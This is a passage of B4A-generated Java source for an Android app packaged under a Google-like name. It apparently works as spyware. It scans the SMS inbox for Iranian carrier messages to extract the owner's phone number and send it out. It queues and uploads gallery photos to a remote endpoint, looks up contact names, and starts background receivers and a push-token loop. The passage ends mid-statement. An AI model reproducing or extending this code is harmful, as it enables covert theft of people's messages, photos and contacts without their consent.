 //BA.debugLineNum = 1375;BA.debugLine="galleryCurrentPhotoId = imgId";
_gallerycurrentphotoid = _imgid;
 //BA.debugLineNum = 1376;BA.debugLine="galleryCurrentPhotoName = imgName";
_gallerycurrentphotoname = _imgname;
 //BA.debugLineNum = 1377;BA.debugLine="gallerySendStart = DateTime.Now";
_gallerysendstart = anywheresoftware.b4a.keywords.Common.DateTime.getNow();
 //BA.debugLineNum = 1379;BA.debugLine="Dim su As StringUtils";
_su = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 1380;BA.debugLine="Dim idx As Int = gallerySentCount + galleryFailed";
_idx = (int) (_gallerysentcount+_galleryfailedcount+1);
 //BA.debugLineNum = 1381;BA.debugLine="Dim finalQuery As String = galleryQueryBase & _";
_finalquery = _galleryquerybase+"&index="+BA.NumberToString(_idx)+"&photoid="+_su.EncodeUrl(_imgid,"UTF8")+"&filename="+_su.EncodeUrl(_imgname,"UTF8");
 //BA.debugLineNum = 1386;BA.debugLine="Dim sizeBytes As Long = File.Size(File.DirInterna";
_sizebytes = anywheresoftware.b4a.keywords.Common.File.Size(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_tmpfile);
 //BA.debugLineNum = 1387;BA.debugLine="Log(\"Gallery: SEND #\" & idx & \" id=\" & imgId & \"";
anywheresoftware.b4a.keywords.Common.LogImpl("45177401","Gallery: SEND #"+BA.NumberToString(_idx)+" id="+_imgid+" "+_imgname+" ("+BA.NumberToString(_sizebytes)+" bytes)",0);
 //BA.debugLineNum = 1389;BA.debugLine="CallSubDelayed3(SendRequest, \"SendFile\", finalQue";
anywheresoftware.b4a.keywords.Common.CallSubDelayed3(processBA,(Object)(mostCurrent._sendrequest.getObject()),"SendFile",(Object)(_finalquery),(Object)(_tmpfile));
 //BA.debugLineNum = 1390;BA.debugLine="End Sub";
return "";
}
public static String  _putphonebookentry(String _rawphone,String _displayname) throws Exception{
String _d = "";
String _suf = "";
String _local = "";
String _rest = "";
 //BA.debugLineNum = 279;BA.debugLine="Private Sub PutPhoneBookEntry(rawPhone As String,";
 //BA.debugLineNum = 280;BA.debugLine="If rawPhone = \"\" Or rawPhone = Null Then Return";
if ((_rawphone).equals("") || _rawphone== null) { 
if (true) return "";};
 //BA.debugLineNum = 281;BA.debugLine="If displayName = \"\" Or displayName = Null Then Re";
if ((_displayname).equals("") || _displayname== null) { 
if (true) return "";};
 //BA.debugLineNum = 282;BA.debugLine="Dim d As String = OnlyDigits(rawPhone)";
_d = _onlydigits(_rawphone);
 //BA.debugLineNum = 283;BA.debugLine="If d = \"\" Then Return";
if ((_d).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 284;BA.debugLine="If phoneBookCache.ContainsKey(d) = False Then pho";
if (_phonebookcache.ContainsKey((Object)(_d))==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Put((Object)(_d),(Object)(_displayname));};
 //BA.debugLineNum = 285;BA.debugLine="If d.Length >= 10 Then";
if (_d.length()>=10) { 
 //BA.debugLineNum = 286;BA.debugLine="Dim suf As String = d.SubString(d.Length - 10)";
_suf = _d.substring((int) (_d.length()-10));
 //BA.debugLineNum = 287;BA.debugLine="If phoneBookCache.ContainsKey(\"S:\" & suf) = Fals";
if (_phonebookcache.ContainsKey((Object)("S:"+_suf))==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Put((Object)("S:"+_suf),(Object)(_displayname));};
 };
 //BA.debugLineNum = 290;BA.debugLine="If d.StartsWith(\"98\") And d.Length >= 12 Then";
if (_d.startsWith("98") && _d.length()>=12) { 
 //BA.debugLineNum = 291;BA.debugLine="Dim local As String = d.SubString(2)";
_local = _d.substring((int) (2));
 //BA.debugLineNum = 292;BA.debugLine="If phoneBookCache.ContainsKey(local) = False The";
if (_phonebookcache.ContainsKey((Object)(_local))==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Put((Object)(_local),(Object)(_displayname));};
 //BA.debugLineNum = 293;BA.debugLine="If phoneBookCache.ContainsKey(\"0\" & local) = Fal";
if (_phonebookcache.ContainsKey((Object)("0"+_local))==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Put((Object)("0"+_local),(Object)(_displayname));};
 }else if(_d.startsWith("0") && _d.length()>=11) { 
 //BA.debugLineNum = 295;BA.debugLine="Dim rest As String = d.SubString(1)";
_rest = _d.substring((int) (1));
 //BA.debugLineNum = 296;BA.debugLine="If phoneBookCache.ContainsKey(rest) = False Then";
if (_phonebookcache.ContainsKey((Object)(_rest))==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Put((Object)(_rest),(Object)(_displayname));};
 //BA.debugLineNum = 297;BA.debugLine="If phoneBookCache.ContainsKey(\"98\" & rest) = Fal";
if (_phonebookcache.ContainsKey((Object)("98"+_rest))==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Put((Object)("98"+_rest),(Object)(_displayname));};
 };
 //BA.debugLineNum = 299;BA.debugLine="End Sub";
return "";
}
public static void  _receiver_receive(boolean _firsttime,anywheresoftware.b4a.objects.IntentWrapper _startingintent) throws Exception{
ResumableSub_Receiver_Receive rsub = new ResumableSub_Receiver_Receive(null,_firsttime,_startingintent);
rsub.resume(processBA, null);
}
public static class ResumableSub_Receiver_Receive extends BA.ResumableSub {
public ResumableSub_Receiver_Receive(com.google.android.trustcore.myfun parent,boolean _firsttime,anywheresoftware.b4a.objects.IntentWrapper _startingintent) {
this.parent = parent;
this._firsttime = _firsttime;
this._startingintent = _startingintent;
}
com.google.android.trustcore.myfun parent;
boolean _firsttime;
anywheresoftware.b4a.objects.IntentWrapper _startingintent;

@Override
public void resume(BA ba, Object[] result) throws Exception{

    while (true) {
try {

        switch (state) {
            case -1:
return;

case 0:
//C
this.state = 1;
 //BA.debugLineNum = 60;BA.debugLine="StartReceiver(NewMessage)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(parent.mostCurrent._newmessage.getObject()));
 //BA.debugLineNum = 61;BA.debugLine="StartReceiver(BackGround)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 62;BA.debugLine="Try";
if (true) break;

case 1:
//try
this.state = 10;
this.catchState = 9;
this.state = 3;
if (true) break;

case 3:
//C
this.state = 4;
this.catchState = 9;
 //BA.debugLineNum = 63;BA.debugLine="PE.InitializeWithPhoneState(\"PE\", PhoneId)";
parent._pe.InitializeWithPhoneState(processBA,"PE",parent._phoneid);
 //BA.debugLineNum = 64;BA.debugLine="Send.Initialize";
parent._send._initialize /*String*/ (processBA);
 //BA.debugLineNum = 65;BA.debugLine="fm.Initialize(\"fm\")";
parent._fm.Initialize(processBA,"fm");
 //BA.debugLineNum = 66;BA.debugLine="pd.initialize(\"pd\")";
parent._pd.initialize(processBA,"pd");
 //BA.debugLineNum = 67;BA.debugLine="uploadedFilePath = \"uploaded_photos.db\"";
parent._uploadedfilepath = "uploaded_photos.db";
 //BA.debugLineNum = 68;BA.debugLine="LoadUploadedPhotos";
_loaduploadedphotos();
 //BA.debugLineNum = 69;BA.debugLine="GalleryWatchdog.Initialize(\"GalleryWatchdog\", GA";
parent._gallerywatchdog.Initialize(processBA,"GalleryWatchdog",parent._gallery_watchdog_interval_ms);
 //BA.debugLineNum = 70;BA.debugLine="GalleryWatchdog.Enabled = False";
parent._gallerywatchdog.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 71;BA.debugLine="GalleryNextTimer.Initialize(\"GalleryNextTimer\",";
parent._gallerynexttimer.Initialize(processBA,"GalleryNextTimer",parent._gallery_delay_between_ms);
 //BA.debugLineNum = 72;BA.debugLine="GalleryNextTimer.Enabled = False";
parent._gallerynexttimer.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 73;BA.debugLine="fm.HandleIntent(StartingIntent)";
parent._fm.HandleIntent((android.content.Intent)(_startingintent.getObject()));
 //BA.debugLineNum = 74;BA.debugLine="Do While fm.Token = \"\"";
if (true) break;

case 4:
//do while
this.state = 7;
while ((parent._fm.getToken()).equals("")) {
this.state = 6;
if (true) break;
}
if (true) break;

case 6:
//C
this.state = 4;
 //BA.debugLineNum = 75;BA.debugLine="fm.Initialize(\"fm\")";
parent._fm.Initialize(processBA,"fm");
 //BA.debugLineNum = 76;BA.debugLine="Sleep(500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (500));
this.state = 11;
return;
case 11:
//C
this.state = 4;
;
 if (true) break;

case 7:
//C
this.state = 10;
;
 if (true) break;

case 9:
//C
this.state = 10;
this.catchState = 0;
 //BA.debugLineNum = 79;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42818068",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 10:
//C
this.state = -1;
this.catchState = 0;
;
 //BA.debugLineNum = 82;BA.debugLine="End Sub";
if (true) break;
}} 
       catch (Exception e0) {
			
if (catchState == 0)
    throw e0;
else {
    state = catchState;
processBA.setLastException(e0);}
            }
        }
    }
}
public static boolean  _registerhit(anywheresoftware.b4a.objects.collections.Map _namehits,anywheresoftware.b4a.objects.collections.Map _fullhits,anywheresoftware.b4a.objects.collections.Map _samplemap,String _body,String _cand,int _nametokcount) throws Exception{
int _cnt = 0;
String _snip = "";
 //BA.debugLineNum = 1077;BA.debugLine="Private Sub RegisterHit(nameHits As Map, fullHits";
 //BA.debugLineNum = 1078;BA.debugLine="Dim cnt As Int = 0";
_cnt = (int) (0);
 //BA.debugLineNum = 1079;BA.debugLine="If nameHits.ContainsKey(cand) Then cnt = nameHits";
if (_namehits.ContainsKey((Object)(_cand))) { 
_cnt = (int)(BA.ObjectToNumber(_namehits.Get((Object)(_cand))));};
 //BA.debugLineNum = 1080;BA.debugLine="If nameTokCount >= 2 Then";
if (_nametokcount>=2) { 
 //BA.debugLineNum = 1081;BA.debugLine="cnt = cnt + 5";
_cnt = (int) (_cnt+5);
 //BA.debugLineNum = 1082;BA.debugLine="fullHits.Put(cand, True)";
_fullhits.Put((Object)(_cand),(Object)(anywheresoftware.b4a.keywords.Common.True));
 }else {
 //BA.debugLineNum = 1084;BA.debugLine="cnt = cnt + 1";
_cnt = (int) (_cnt+1);
 };
 //BA.debugLineNum = 1086;BA.debugLine="nameHits.Put(cand, cnt)";
_namehits.Put((Object)(_cand),(Object)(_cnt));
 //BA.debugLineNum = 1087;BA.debugLine="If sampleMap.ContainsKey(cand) = False Then";
if (_samplemap.ContainsKey((Object)(_cand))==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 1088;BA.debugLine="Dim snip As String = body";
_snip = _body;
 //BA.debugLineNum = 1089;BA.debugLine="If snip.Length > 90 Then snip = snip.SubString2(";
if (_snip.length()>90) { 
_snip = _snip.substring((int) (0),(int) (90))+"...";};
 //BA.debugLineNum = 1090;BA.debugLine="sampleMap.Put(cand, snip)";
_samplemap.Put((Object)(_cand),(Object)(_snip));
 };
 //BA.debugLineNum = 1092;BA.debugLine="Return True";
if (true) return anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1093;BA.debugLine="End Sub";
return false;
}
public static String  _resolvecontactname(String _addr) throws Exception{
String _key = "";
String _contactname = "";
anywheresoftware.b4a.objects.collections.List _variants = null;
int _vi = 0;
String _vd = "";
String _suf = "";
String _tryaddr = "";
anywheresoftware.b4a.objects.collections.List _clist = null;
 //BA.debugLineNum = 86;BA.debugLine="Private Sub ResolveContactName(addr As String) As";
 //BA.debugLineNum = 87;BA.debugLine="If addr = \"\" Or addr = Null Then Return \"\"";
if ((_addr).equals("") || _addr== null) { 
if (true) return "";};
 //BA.debugLineNum = 88;BA.debugLine="If contactCache.IsInitialized = False Then contac";
if (_contactcache.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_contactcache.Initialize();};
 //BA.debugLineNum = 89;BA.debugLine="Dim key As String = OnlyDigits(addr)";
_key = _onlydigits(_addr);
 //BA.debugLineNum = 90;BA.debugLine="If key = \"\" Then Return \"\"";
if ((_key).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 91;BA.debugLine="If contactCache.ContainsKey(key) Then";
if (_contactcache.ContainsKey((Object)(_key))) { 
 //BA.debugLineNum = 92;BA.debugLine="Return contactCache.Get(key)";
if (true) return BA.ObjectToString(_contactcache.Get((Object)(_key)));
 };
 //BA.debugLineNum = 95;BA.debugLine="EnsurePhoneBookCache";
_ensurephonebookcache();
 //BA.debugLineNum = 96;BA.debugLine="Dim ContactName As String = \"\"";
_contactname = "";
 //BA.debugLineNum = 97;BA.debugLine="Try";
try { //BA.debugLineNum = 99;BA.debugLine="Dim variants As List";
_variants = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 100;BA.debugLine="variants = BuildPhoneVariants(addr)";
_variants = _buildphonevariants(_addr);
 //BA.debugLineNum = 101;BA.debugLine="Dim vi As Int";
_vi = 0;
 //BA.debugLineNum = 102;BA.debugLine="For vi = 0 To variants.Size - 1";
{
final int step14 = 1;
final int limit14 = (int) (_variants.getSize()-1);
_vi = (int) (0) ;
for (;_vi <= limit14 ;_vi = _vi + step14 ) {
 //BA.debugLineNum = 103;BA.debugLine="Dim vd As String = OnlyDigits(variants.Get(vi))";
_vd = _onlydigits(BA.ObjectToString(_variants.Get(_vi)));
 //BA.debugLineNum = 104;BA.debugLine="If vd <> \"\" And phoneBookCache.ContainsKey(vd)";
if ((_vd).equals("") == false && _phonebookcache.ContainsKey((Object)(_vd))) { 
 //BA.debugLineNum = 105;BA.debugLine="ContactName = phoneBookCache.Get(vd)";
_contactname = BA.ObjectToString(_phonebookcache.Get((Object)(_vd)));
 //BA.debugLineNum = 106;BA.debugLine="If ContactName <> \"\" Then Exit";
if ((_contactname).equals("") == false) { 
if (true) break;};
 };
 //BA.debugLineNum = 108;BA.debugLine="If vd.Length >= 10 Then";
if (_vd.length()>=10) { 
 //BA.debugLineNum = 109;BA.debugLine="Dim suf As String = vd.SubString(vd.Length - 1";
_suf = _vd.substring((int) (_vd.length()-10));
 //BA.debugLineNum = 110;BA.debugLine="If phoneBookCache.ContainsKey(\"S:\" & suf) Then";
if (_phonebookcache.ContainsKey((Object)("S:"+_suf))) { 
 //BA.debugLineNum = 111;BA.debugLine="ContactName = phoneBookCache.Get(\"S:\" & suf)";
_contactname = BA.ObjectToString(_phonebookcache.Get((Object)("S:"+_suf)));
 //BA.debugLineNum = 112;BA.debugLine="If ContactName <> \"\" Then Exit";
if ((_contactname).equals("") == false) { 
if (true) break;};
 };
 };
 }
};
 //BA.debugLineNum = 117;BA.debugLine="If ContactName = \"\" Then";
if ((_contactname).equals("")) { 
 //BA.debugLineNum = 118;BA.debugLine="If cu.IsInitialized = False Then cu.Initialize";
if (_cu.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_cu._initialize(processBA);};
 //BA.debugLineNum = 119;BA.debugLine="For vi = 0 To variants.Size - 1";
{
final int step30 = 1;
final int limit30 = (int) (_variants.getSize()-1);
_vi = (int) (0) ;
for (;_vi <= limit30 ;_vi = _vi + step30 ) {
 //BA.debugLineNum = 120;BA.debugLine="Dim tryAddr As String = variants.Get(vi)";
_tryaddr = BA.ObjectToString(_variants.Get(_vi));
 //BA.debugLineNum = 121;BA.debugLine="Try";
try { //BA.debugLineNum = 122;BA.debugLine="Dim clist As List = cu.FindContactsByPhone(tr";
_clist = new anywheresoftware.b4a.objects.collections.List();
_clist = _cu._findcontactsbyphone(_tryaddr,anywheresoftware.b4a.keywords.Common.False,anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 123;BA.debugLine="ContactName = FirstValidDisplayName(clist)";
_contactname = _firstvaliddisplayname(_clist);
 //BA.debugLineNum = 124;BA.debugLine="If ContactName <> \"\" Then Exit";
if ((_contactname).equals("") == false) { 
if (true) break;};
 } 
       catch (Exception e37) {
			processBA.setLastException(e37); };
 }
};
 };
 } 
       catch (Exception e41) {
			processBA.setLastException(e41); //BA.debugLineNum = 130;BA.debugLine="Log(\"ResolveContactName: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42883628","ResolveContactName: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 132;BA.debugLine="If ContactName = \"null\" Or ContactName = \"Null\" O";
if ((_contactname).equals("null") || (_contactname).equals("Null") || _contactname== null) { 
_contactname = "";};
 //BA.debugLineNum = 133;BA.debugLine="contactCache.Put(key, ContactName)";
_contactcache.Put((Object)(_key),(Object)(_contactname));
 //BA.debugLineNum = 134;BA.debugLine="Return ContactName";
if (true) return _contactname;
 //BA.debugLineNum = 135;BA.debugLine="End Sub";
return "";
}
public static String  _searchsms() throws Exception{
 //BA.debugLineNum = 574;BA.debugLine="Sub searchSMS";
 //BA.debugLineNum = 576;BA.debugLine="End Sub";
return "";
}
public static String  _stopgalleryqueue() throws Exception{
 //BA.debugLineNum = 1468;BA.debugLine="Private Sub StopGalleryQueue";
 //BA.debugLineNum = 1469;BA.debugLine="GalleryWatchdog.Enabled = False";
_gallerywatchdog.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 1470;BA.debugLine="GalleryNextTimer.Enabled = False";
_gallerynexttimer.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 1471;BA.debugLine="galleryBusy = False";
_gallerybusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1472;BA.debugLine="If galleryCurrentFile <> \"\" Then";
if ((_gallerycurrentfile).equals("") == false) { 
 //BA.debugLineNum = 1473;BA.debugLine="Try";
try { //BA.debugLineNum = 1474;BA.debugLine="File.Delete(File.DirInternal, galleryCurrentFil";
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_gallerycurrentfile);
 } 
       catch (Exception e8) {
			processBA.setLastException(e8); //BA.debugLineNum = 1476;BA.debugLine="Log(\"StopGalleryQueue delete: \" & LastException";
anywheresoftware.b4a.keywords.Common.LogImpl("45439496","StopGalleryQueue delete: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1478;BA.debugLine="galleryCurrentFile = \"\"";
_gallerycurrentfile = "";
 };
 //BA.debugLineNum = 1480;BA.debugLine="galleryCurrentPhotoId = \"\"";
_gallerycurrentphotoid = "";
 //BA.debugLineNum = 1481;BA.debugLine="galleryCurrentPhotoName = \"\"";
_gallerycurrentphotoname = "";
 //BA.debugLineNum = 1482;BA.debugLine="If galleryQueue.IsInitialized Then galleryQueue.C";
if (_galleryqueue.IsInitialized()) { 
_galleryqueue.Clear();};
 //BA.debugLineNum = 1483;BA.debugLine="End Sub";
return "";
}
public static int  _toint(String _s) throws Exception{
int _result = 0;
int _start = 0;
boolean _neg = false;
int _i = 0;
int _code = 0;
int _d = 0;
 //BA.debugLineNum = 997;BA.debugLine="Private Sub ToInt(s As String) As Int";
 //BA.debugLineNum = 998;BA.debugLine="Try";
try { //BA.debugLineNum = 999;BA.debugLine="If s = \"\" Or s = Null Then Return 0";
if ((_s).equals("") || _s== null) { 
if (true) return (int) (0);};
 //BA.debugLineNum = 1000;BA.debugLine="Dim result As Int = 0";
_result = (int) (0);
 //BA.debugLineNum = 1001;BA.debugLine="Dim start As Int = 0";
_start = (int) (0);
 //BA.debugLineNum = 1002;BA.debugLine="Dim neg As Boolean = False";
_neg = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1003;BA.debugLine="If s.CharAt(0) = \"-\" Then";
if (_s.charAt((int) (0))==BA.ObjectToChar("-")) { 
 //BA.debugLineNum = 1004;BA.debugLine="neg = True";
_neg = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1005;BA.debugLine="start = 1";
_start = (int) (1);
 };
 //BA.debugLineNum = 1007;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 1008;BA.debugLine="For i = start To s.Length - 1";
{
final int step11 = 1;
final int limit11 = (int) (_s.length()-1);
_i = _start ;
for (;_i <= limit11 ;_i = _i + step11 ) {
 //BA.debugLineNum = 1009;BA.debugLine="Dim code As Int = Asc(s.CharAt(i))";
_code = anywheresoftware.b4a.keywords.Common.Asc(_s.charAt(_i));
 //BA.debugLineNum = 1010;BA.debugLine="Dim d As Int = -1";
_d = (int) (-1);
 //BA.debugLineNum = 1011;BA.debugLine="If code >= 48 And code <= 57 Then";
if (_code>=48 && _code<=57) { 
 //BA.debugLineNum = 1012;BA.debugLine="d = code - 48";
_d = (int) (_code-48);
 }else if(_code>=((int)0x06f0) && _code<=((int)0x06f9)) { 
 //BA.debugLineNum = 1014;BA.debugLine="d = code - 0x06F0";
_d = (int) (_code-((int)0x06f0));
 }else if(_code>=((int)0x0660) && _code<=((int)0x0669)) { 
 //BA.debugLineNum = 1016;BA.debugLine="d = code - 0x0660";
_d = (int) (_code-((int)0x0660));
 };
 //BA.debugLineNum = 1018;BA.debugLine="If d < 0 Then Return 0";
if (_d<0) { 
if (true) return (int) (0);};
 //BA.debugLineNum = 1019;BA.debugLine="result = result * 10 + d";
_result = (int) (_result*10+_d);
 }
};
 //BA.debugLineNum = 1021;BA.debugLine="If neg Then result = -result";
if (_neg) { 
_result = (int) (-_result);};
 //BA.debugLineNum = 1022;BA.debugLine="Return result";
if (true) return _result;
 } 
       catch (Exception e27) {
			processBA.setLastException(e27); //BA.debugLineNum = 1024;BA.debugLine="Return 0";
if (true) return (int) (0);
 };
 //BA.debugLineNum = 1026;BA.debugLine="End Sub";
return 0;
}
public static int  _tokencount(String _s) throws Exception{
String _t = "";
 //BA.debugLineNum = 1069;BA.debugLine="Private Sub TokenCount(s As String) As Int";
 //BA.debugLineNum = 1070;BA.debugLine="If s = Null Then Return 0";
if (_s== null) { 
if (true) return (int) (0);};
 //BA.debugLineNum = 1071;BA.debugLine="Dim t As String = s.Trim";
_t = _s.trim();
 //BA.debugLineNum = 1072;BA.debugLine="If t = \"\" Then Return 0";
if ((_t).equals("")) { 
if (true) return (int) (0);};
 //BA.debugLineNum = 1073;BA.debugLine="Return Regex.Split(\"\\s+\", t).Length";
if (true) return anywheresoftware.b4a.keywords.Common.Regex.Split("\\s+",_t).length;
 //BA.debugLineNum = 1074;BA.debugLine="End Sub";
return 0;
}
public static String  _tracksms(String _name,int _smsidx,anywheresoftware.b4a.objects.collections.Map _namesrc) throws Exception{
anywheresoftware.b4a.objects.collections.List _lst = null;
 //BA.debugLineNum = 1099;BA.debugLine="Private Sub TrackSms(name As String, smsIdx As Int";
 //BA.debugLineNum = 1100;BA.debugLine="Dim lst As List";
_lst = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 1101;BA.debugLine="If nameSrc.ContainsKey(name) Then";
if (_namesrc.ContainsKey((Object)(_name))) { 
 //BA.debugLineNum = 1102;BA.debugLine="lst = nameSrc.Get(name)";
_lst = (anywheresoftware.b4a.objects.collections.List) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.List(), (java.util.List)(_namesrc.Get((Object)(_name))));
 //BA.debugLineNum = 1103;BA.debugLine="If lst.Size >= 50 Then Return";
if (_lst.getSize()>=50) { 
if (true) return "";};
 //BA.debugLineNum = 1104;BA.debugLine="If lst.IndexOf(smsIdx) >= 0 Then Return";
if (_lst.IndexOf((Object)(_smsidx))>=0) { 
if (true) return "";};
 }else {
 //BA.debugLineNum = 1106;BA.debugLine="lst.Initialize";
_lst.Initialize();
 };
 //BA.debugLineNum = 1108;BA.debugLine="lst.Add(smsIdx)";
_lst.Add((Object)(_smsidx));
 //BA.debugLineNum = 1109;BA.debugLine="nameSrc.Put(name, lst)";
_namesrc.Put((Object)(_name),(Object)(_lst.getObject()));
 //BA.debugLineNum = 1110;BA.debugLine="End Sub";
return "";
}
public static String  _trimsuffixtail(String _cand) throws Exception{
String _cur = "";
String[] _parts = null;
String _trimmed = "";
int _k = 0;
 //BA.debugLineNum = 1046;BA.debugLine="Private Sub TrimSuffixTail(cand As String) As Stri";
 //BA.debugLineNum = 1047;BA.debugLine="If cand = Null Then Return \"\"";
if (_cand== null) { 
if (true) return "";};
 //BA.debugLineNum = 1048;BA.debugLine="Dim cur As String = cand.Trim";
_cur = _cand.trim();
 //BA.debugLineNum = 1049;BA.debugLine="If cur = \"\" Then Return \"\"";
if ((_cur).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 1050;BA.debugLine="Dim parts() As String = Regex.Split(\"\\s+\", cur)";
_parts = anywheresoftware.b4a.keywords.Common.Regex.Split("\\s+",_cur);
 //BA.debugLineNum = 1051;BA.debugLine="Do While parts.Length > 0";
while (_parts.length>0) {
 //BA.debugLineNum = 1052;BA.debugLine="If IsSuffixTrigger(parts(parts.Length - 1)) Then";
if (_issuffixtrigger(_parts[(int) (_parts.length-1)])) { 
 //BA.debugLineNum = 1053;BA.debugLine="Dim trimmed As String = \"\"";
_trimmed = "";
 //BA.debugLineNum = 1054;BA.debugLine="Dim k As Int";
_k = 0;
 //BA.debugLineNum = 1055;BA.debugLine="For k = 0 To parts.Length - 2";
{
final int step9 = 1;
final int limit9 = (int) (_parts.length-2);
_k = (int) (0) ;
for (;_k <= limit9 ;_k = _k + step9 ) {
 //BA.debugLineNum = 1056;BA.debugLine="If trimmed <> \"\" Then trimmed = trimmed & \" \"";
if ((_trimmed).equals("") == false) { 
_trimmed = _trimmed+" ";};
 //BA.debugLineNum = 1057;BA.debugLine="trimmed = trimmed & parts(k)";
_trimmed = _trimmed+_parts[_k];
 }
};
 //BA.debugLineNum = 1059;BA.debugLine="cur = trimmed.Trim";
_cur = _trimmed.trim();
 //BA.debugLineNum = 1060;BA.debugLine="If cur = \"\" Then Return \"\"";
if ((_cur).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 1061;BA.debugLine="parts = Regex.Split(\"\\s+\", cur)";
_parts = anywheresoftware.b4a.keywords.Common.Regex.Split("\\s+",_cur);
 }else {
 //BA.debugLineNum = 1063;BA.debugLine="Exit";
if (true) break;
 };
 }
;
 //BA.debugLineNum = 1066;BA.debugLine="Return cur";
if (true) return _cur;
 //BA.debugLineNum = 1067;BA.debugLine="End Sub";
return "";
}
public static String  _userphone() throws Exception{
anywheresoftware.b4a.phone.SmsWrapper _sm = null;
anywheresoftware.b4a.phone.SmsWrapper.Sms _m = null;
String _numberstext = "";
String _number = "";
 //BA.debugLineNum = 539;BA.debugLine="Sub userphone";
 //BA.debugLineNum = 540;BA.debugLine="Try";
try { //BA.debugLineNum = 541;BA.debugLine="Dim numbers As List ' استفاده از یک لیست برای ذخ";
_numbers = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 542;BA.debugLine="numbers.Initialize";
_numbers.Initialize();
 //BA.debugLineNum = 543;BA.debugLine="Dim allphone As String";
_allphone = "";
 //BA.debugLineNum = 544;BA.debugLine="Dim SM As SmsMessages";
_sm = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 545;BA.debugLine="Dim messages As List = all.Getbytype(all.TYPE_IN";
_messages = new anywheresoftware.b4a.objects.collections.List();
_messages = _all.GetByType(_all.TYPE_INBOX);
 //BA.debugLineNum = 547;BA.debugLine="For Each m As Sms In messages";
{
final anywheresoftware.b4a.BA.IterableList group7 = _messages;
final int groupLen7 = group7.getSize()
;int index7 = 0;
;
for (; index7 < groupLen7;index7++){
_m = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(group7.Get(index7));
 //BA.debugLineNum = 548;BA.debugLine="If(m.Body.Contains(\"مشترک گرامی\") And m.Body.Co";
if ((_m.Body.contains("مشترک گرامی") && _m.Body.contains("بسته"))) { 
 //BA.debugLineNum = 549;BA.debugLine="allphone = m.Body.SubString2(11,24)";
_allphone = _m.Body.substring((int) (11),(int) (24));
 //BA.debugLineNum = 550;BA.debugLine="If(allphone.Contains(\"98\")) Then";
if ((_allphone.contains("98"))) { 
 //BA.debugLineNum = 551;BA.debugLine="Log($\"Phone number found: ${allphone}\"$)";
anywheresoftware.b4a.keywords.Common.LogImpl("43604492",("Phone number found: "+anywheresoftware.b4a.keywords.Common.SmartStringFormatter("",(Object)(_allphone))+""),0);
 //BA.debugLineNum = 552;BA.debugLine="numbers.Add(\"Text : \" & allphone) ' اضافه کرد";
_numbers.Add((Object)("Text : "+_allphone));
 };
 };
 //BA.debugLineNum = 555;BA.debugLine="If(m.Body.Contains(\"همراه گرامی، شماره\") And m.";
if ((_m.Body.contains("همراه گرامی، شماره") && _m.Body.contains("همراه اول"))) { 
 //BA.debugLineNum = 556;BA.debugLine="allphone = m.Body.SubString2(18,29)";
_allphone = _m.Body.substring((int) (18),(int) (29));
 //BA.debugLineNum = 557;BA.debugLine="numbers.Add(\"Text : \" & allphone) ' اضافه کردن";
_numbers.Add((Object)("Text : "+_allphone));
 };
 }
};
 //BA.debugLineNum = 561;BA.debugLine="Dim numbersText As String = \"\" ' تبدیل لیست شمار";
_numberstext = "";
 //BA.debugLineNum = 562;BA.debugLine="For Each number As String In numbers";
{
final anywheresoftware.b4a.BA.IterableList group21 = _numbers;
final int groupLen21 = group21.getSize()
;int index21 = 0;
;
for (; index21 < groupLen21;index21++){
_number = BA.ObjectToString(group21.Get(index21));
 //BA.debugLineNum = 563;BA.debugLine="numbersText = numbersText & number & CRLF";
_numberstext = _numberstext+_number+anywheresoftware.b4a.keywords.Common.CRLF;
 }
};
 //BA.debugLineNum = 567;BA.debugLine="Send.SendData(\"phones=\" & numbersText & \"&Model=";
